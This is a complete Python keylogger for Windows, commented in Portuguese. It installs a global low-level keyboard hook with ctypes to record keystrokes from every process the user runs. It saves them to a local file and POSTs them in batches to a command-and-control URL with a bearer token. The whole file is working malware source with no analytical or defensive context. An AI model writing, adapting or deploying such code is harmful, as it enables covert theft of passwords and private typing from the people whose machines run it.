#!/usr/bin/env python3
# agent_windows.py — keylogger para Windows (so stdlib: ctypes + urllib)
# WH_KEYBOARD_LL global: pega tecla de qualquer processo do usuario.
# Uso: python agent_windows.py --c2 http://host:8080/ingest --token X
# Tambem aceita --local keys.jsonl para gravar em disco (fica gravando sempre).
import argparse
import ctypes
import ctypes.wintypes as wt
import json
import os
import queue
import threading
import time
import urllib.request

user32 = ctypes.WinDLL("user32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

WH_KEYBOARD_LL = 13
WM_KEYDOWN = 0x0100
WM_SYSKEYDOWN = 0x0104

VK = {0x08: "<backspace>", 0x09: "<tab>", 0x0D: "<enter>", 0x1B: "<esc>",
      0x20: " ", 0x10: "<shift>", 0x11: "<ctrl>", 0x12: "<alt>",
      0x2E: "<delete>", 0x25: "<left>", 0x26: "<up>", 0x27: "<right>", 0x28: "<down>"}
NAMES = {}
for c in "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789":
    NAMES[ord(c)] = c.lower()

LRESULT = ctypes.c_ssize_t
HOOKPROC = ctypes.WINFUNCTYPE(LRESULT, ctypes.c_int, wt.WPARAM, wt.LPARAM)
user32.SetWindowsHookExW.restype = wt.HHOOK
user32.SetWindowsHookExW.argtypes = [ctypes.c_int, HOOKPROC, wt.HINSTANCE, wt.DWORD]
user32.CallNextHookEx.restype = LRESULT
user32.CallNextHookEx.argtypes = [wt.HHOOK, ctypes.c_int, wt.WPARAM, wt.LPARAM]
user32.GetMessageW.argtypes = [ctypes.POINTER(wt.MSG), wt.HWND, wt.UINT, wt.UINT]

buf = queue.Queue()
local_path = None


def worker(c2, token, interval):
    while True:
        time.sleep(interval)
        batch = []
        while not buf.empty() and len(batch) < 500:
            batch.append(buf.get())
        if not batch:
            continue
        if local_path:
            try:
                with open(local_path, "a", encoding="utf-8") as f:
                    for r in batch:
                        f.write(json.dumps(r, ensure_ascii=False) + "\n")
            except OSError:
                pass
        if not c2:
            continue
        data = json.dumps(batch, ensure_ascii=False).encode("utf-8")
        req = urllib.request.Request(c2, data=data, method="POST")
        req.add_header("Content-Type", "application/json")
        req.add_header("Authorization", "Bearer " + token)
        try:
            urllib.request.urlopen(req, timeout=20).read()
        except Exception:
            pass


def proc(nCode, wParam, lParam):
    if nCode == 0 and wParam in (WM_KEYDOWN, WM_SYSKEYDOWN):
        vk = ctypes.cast(lParam, ctypes.POINTER(wt.DWORD))[0]
        ch = VK.get(vk) or NAMES.get(vk) or ("<0x%02X>" % (vk & 0xFF))
        buf.put({"ts": time.strftime("%Y-%m-%dT%H:%M:%S"), "app": "win",
                 "kind": "key", "vk": vk, "text": ch})
    return user32.CallNextHookEx(None, nCode, wParam, lParam)


def main():
    global local_path
    ap = argparse.ArgumentParser()
    ap.add_argument("--c2", default="")
    ap.add_argument("--token", default="")
    ap.add_argument("--local", default="")
    ap.add_argument("--interval", type=float, default=15.0)
    a = ap.parse_args()
    local_path = a.local or None
    threading.Thread(target=worker, args=(a.c2, a.token, a.interval), daemon=True).start()
    hk = user32.SetWindowsHookExW(WH_KEYBOARD_LL, HOOKPROC(proc), kernel32.GetModuleHandleW(None), 0)
    if not hk:
        raise SystemExit("falha ao instalar o hook: %d" % ctypes.get_last_error())
    msg = wt.MSG()
    while user32.GetMessageW(ctypes.byref(msg), None, 0, 0) > 0:
        pass


if __name__ == "__main__":
    main()
